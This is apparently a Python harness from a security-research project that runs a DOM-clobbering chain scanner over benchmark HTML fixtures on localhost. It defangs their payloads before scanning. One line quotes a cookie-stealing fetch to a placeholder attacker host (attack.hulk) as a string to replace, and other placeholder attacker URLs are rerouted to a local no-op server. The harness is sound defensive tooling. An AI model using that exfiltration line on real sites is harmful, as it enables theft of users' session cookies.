#!/usr/bin/env python3
"""Run the necessity-based chain scanner over the multi-gadget fixtures.

Two modes answer two different questions:

  seeded   the fixture keeps its documented payload, as in the original
           benchmark. This measures whether necessity analysis can *explain*
           a chain the fixture already demonstrates.

  stripped the fixture's own clobbering payload is removed, so the scanner
           must synthesize the markup from anchors alone. This measures
           whether the scanner finds a chain *without* being handed one.

The payload block is the region between the fixture's CLOBBERING PAYLOAD
banner and the first executable <script>. Removing it leaves the vulnerable
application code untouched.
"""

import argparse
import json
import os
import re
import socket
import subprocess
import tempfile
import threading
import time
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
SCAN = REPO / "tasks" / "dom-clobbering-site-scan" / "scan-necessary.sh"


def free_port():
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


class QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass


class NoopScriptHandler(SimpleHTTPRequestHandler):
    """Answers placeholder attacker hosts with a harmless script."""

    def do_GET(self):
        body = b"console.log('LOCAL_NOOP_SCRIPT_LOADED');\n"
        self.send_response(200)
        self.send_header("Content-Type", "application/javascript")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def strip_payload(html, name):
    """Remove the documented clobbering payload, keeping application code.

    The payload region is everything between the body start and the first
    executable <script>. It holds two kinds of markup:

      - clobbering gadgets — the attacker's shapes (<img name=...>,
        <form id=...>, <a id/name ... data-*>) that the scanner must
        re-synthesize in `stripped` mode;
      - benign application scaffolding — container elements the app code
        writes into (e.g. chain_09's <div id="cusdis-comments">, the
        insertAdjacentHTML sink's base).

    Stripping the whole region removed the scaffolding too, which made
    chain_09's sink base null and recorded an *invalid* experiment (a strip
    artifact, not a grammar gap). The rule here keeps the scaffolding: an
    element is a gadget if it is an <img>/<form>/<a> carrying a clobbering
    attribute (`name=`, or `id=` together with a payload attribute such as
    `data-*`/`href`/`src`); a plain container (a <div>, or any element
    without those attributes) is kept. This is the recorded resolution of
    the `strip_payload` question — chain_09's invalid verdict was about the
    preprocessing removing a required component, not the grammar, so the
    container is preserved and chain_09 becomes a valid experiment.
    """
    uncommented = re.sub(r"<!--[\s\S]*?-->", lambda m: " " * len(m.group()), html)
    first_script = re.search(r"<script\b", uncommented, re.IGNORECASE)
    if not first_script:
        raise RuntimeError(f"{name}: no executable script found")
    body = re.search(r"<body\b[^>]*>", html, re.IGNORECASE)
    if not body:
        raise RuntimeError(f"{name}: no body element found")
    start = body.end()
    end = first_script.start()
    if end <= start:
        raise RuntimeError(f"{name}: script precedes body start")

    region = html[start:end]
    lower = region.lower()

    # Walk the region element by element. Drop a clobbering gadget (and its
    # closing tag when paired); keep comments and benign scaffolding.
    #
    # A gadget is an <img>/<form>/<a> that carries a clobbering attribute:
    # `name=`, or `id=` (these three tags appear in the payload region only
    # as carriers — a bare <form id> is the second half of a two-form
    # collection shape and must go too). Any other element (a <div>, a
    # <span>, ...) is application scaffolding and is kept, which is what
    # preserves chain_09's <div id="cusdis-comments">.
    gadget_open = re.compile(r"<(img|form|a)\b[^>]*>", re.IGNORECASE)
    clobber_attr = re.compile(r"\bname\s*=|\bid\s*=", re.IGNORECASE)

    kept = []
    pos = 0
    while pos < len(region):
        comment = region.find("<!--", pos)
        elem = gadget_open.search(region, pos)
        # The next structural token is whichever comes first.
        if comment != -1 and (elem is None or comment < elem.start()):
            kept.append(region[pos:comment])
            close = region.find("-->", comment)
            end_comment = close + 3 if close != -1 else len(region)
            kept.append(region[comment:end_comment])  # keep the comment
            pos = end_comment
            continue
        if elem is None:
            kept.append(region[pos:])
            break
        kept.append(region[pos:elem.start()])
        tag_open = elem.group(0)
        tag_name = elem.group(1).lower()
        if clobber_attr.search(tag_open):
            # A clobbering gadget: drop it and its paired closing tag.
            closing = f"</{tag_name}>"
            close_idx = lower.find(closing, elem.end())
            pos = close_idx + len(closing) if close_idx != -1 else elem.end()
        else:
            kept.append(tag_open)
            pos = elem.end()

    return html[:start] + "\n" + "".join(kept) + "\n" + html[end:]


def prepare(dataset, mode, sink_port, dest):
    for source in sorted(dataset.glob("chain_*.html")):
        html = source.read_text(encoding="utf-8")
        if mode == "stripped":
            html = strip_payload(html, source.name)
        html = html.replace("fetch('https://attack.hulk/x?c='+document.cookie)",
                            "console.log('SAFE_CHAIN_10_REACHED')")
        html = html.replace("alert(document.domain)", "console.log('SAFE_CHAIN_08_REACHED')")
        html = html.replace("alert(1)", "console.log('SAFE_DOMC_HANDLER_REACHED')")
        html = html.replace("https://attack.hulk", f"https://127.0.0.1:{sink_port}")
        html = html.replace("http://attack.hulk", f"http://127.0.0.1:{sink_port}")
        html = html.replace("https://xxx.xxx.xxx", f"https://127.0.0.1:{sink_port}")
        (dest / source.name).write_text(html, encoding="utf-8")
    return dest
def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--dataset", default=str(REPO.parent / "data" / "multi-gadget-chains"))
    parser.add_argument("--proxy-port", type=int, default=8899)
    parser.add_argument("--mode", choices=("seeded", "stripped"), default="seeded")
    parser.add_argument("--only", nargs="*", default=None, help="fixture stems to run")
    parser.add_argument("--output-dir", default=None)
    parser.add_argument("--max-ablations", type=int, default=12)
    parser.add_argument("--candidate-href", default=None,
                        help="URL the synthesized candidate carriers point at. "
                             "Defaults to a cross-origin URL so fixtures that "
                             "gate on a cross-origin check (chain_02/08/10) can "
                             "reach their sink; pass the site URL to force "
                             "same-origin.")
    args = parser.parse_args()

    dataset = Path(args.dataset).resolve()
    if not SCAN.is_file():
        raise SystemExit(f"Missing scanner driver: {SCAN}")

    site_port, sink_port = free_port(), free_port()
    while sink_port == site_port:
        sink_port = free_port()
    safe_dir = Path(tempfile.mkdtemp(prefix="hulk-necessity-"))
    prepare(dataset, args.mode, sink_port, safe_dir)

    site_server = ThreadingHTTPServer(("127.0.0.1", site_port),
                                      partial(QuietHandler, directory=str(safe_dir)))
    sink_server = ThreadingHTTPServer(("127.0.0.1", sink_port), NoopScriptHandler)
    for server in (site_server, sink_server):
        threading.Thread(target=server.serve_forever, daemon=True).start()
    time.sleep(0.2)

    output_root = Path(args.output_dir) if args.output_dir else Path(tempfile.mkdtemp(prefix="hulk-necessity-out-"))
    output_root.mkdir(parents=True, exist_ok=True)

    # The candidate carriers (anchors, imgs, forms) point at this URL. The
    # fixtures that gate their chain on a cross-origin check
    # (`!scriptUrl.startsWith(window.location.origin)`) only reach their sink
    # when the carrier is cross-origin, so the default is a distinct host. The
    # sink server answers any path, so the carrier resolves regardless.
    candidate_href = args.candidate_href or f"https://candidate.hulk/x/"

    fixtures = sorted(safe_dir.glob("chain_*.html"))
    if args.only:
        fixtures = [f for f in fixtures if f.stem in args.only]

    print(f"Mode: {args.mode} | fixtures: {len(fixtures)} | site port: {site_port}")
    print(f"Candidate href: {candidate_href}")
    print(f"Safe copies: {safe_dir}")
    print(f"Reports:     {output_root}\n")

    results = []
    for page in fixtures:
        url = f"http://127.0.0.1:{site_port}/{page.name}"
        env = os.environ.copy()
        env["HULK_MAX_ABLATIONS"] = str(args.max_ablations)
        proc = subprocess.run([str(SCAN), url, str(args.proxy_port), str(output_root),
                               "--candidate-href", candidate_href],
                              cwd=REPO, env=env, text=True, capture_output=True)
        log_path = output_root / f"{page.stem}.log"
        log_path.write_text(proc.stdout + "\n" + proc.stderr, encoding="utf-8")
        report_path = output_root / f"{page.stem}.necessity-report.json"
        report = json.loads(report_path.read_text()) if report_path.exists() else {}

        baseline = next((r for r in report.get("rounds", []) if r["label"] == "baseline"), {})
        full = next((r for r in report.get("rounds", []) if r["label"] == "full-set"), {})
        row = {
            "fixture": page.name,
            "baseline_flows": len(baseline.get("flows", [])),
            "baseline_observed": baseline.get("observed", []),
            "fullset_flows": len(full.get("flows", [])),
            "verdict": report.get("verdict"),
            "chain": [f"{r['name']}@{r['location']}" for r in report.get("chain", [])],
            "necessary": report.get("necessary", []),
            "not_necessary": report.get("notNecessary", []),
            "sinks": report.get("sinks", []),
            "returncode": proc.returncode,
        }
        results.append(row)
        print(f"{page.name}")
        print(f"   baseline flows={row['baseline_flows']} observed={row['baseline_observed']}")
        print(f"   verdict={row['verdict']} chain={' -> '.join(row['chain']) or '(none)'}")
        print(f"   necessary={row['necessary']} notNecessary={row['not_necessary']}")
        if proc.returncode != 0:
            print(f"   EXIT {proc.returncode}; see {log_path}")
            print(proc.stderr[-800:])
        print()

    summary = {
        "mode": args.mode,
        "dataset": str(dataset),
        "fixtures": results,
        "counts": {
            "total": len(results),
            "chain": sum(1 for r in results if r["verdict"] == "chain"),
            "single_gadget": sum(1 for r in results if r["verdict"] == "single-gadget"),
            "no_chain": sum(1 for r in results if r["verdict"] == "no-chain"),
            "no_flow": sum(1 for r in results if r["verdict"] == "no-flow"),
        },
    }
    (output_root / "necessity-summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")

    print("=" * 70)
    print(f"SUMMARY ({args.mode})")
    print(json.dumps(summary["counts"], indent=2))
    print(f"Summary: {output_root / 'necessity-summary.json'}")

    for server in (site_server, sink_server):
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()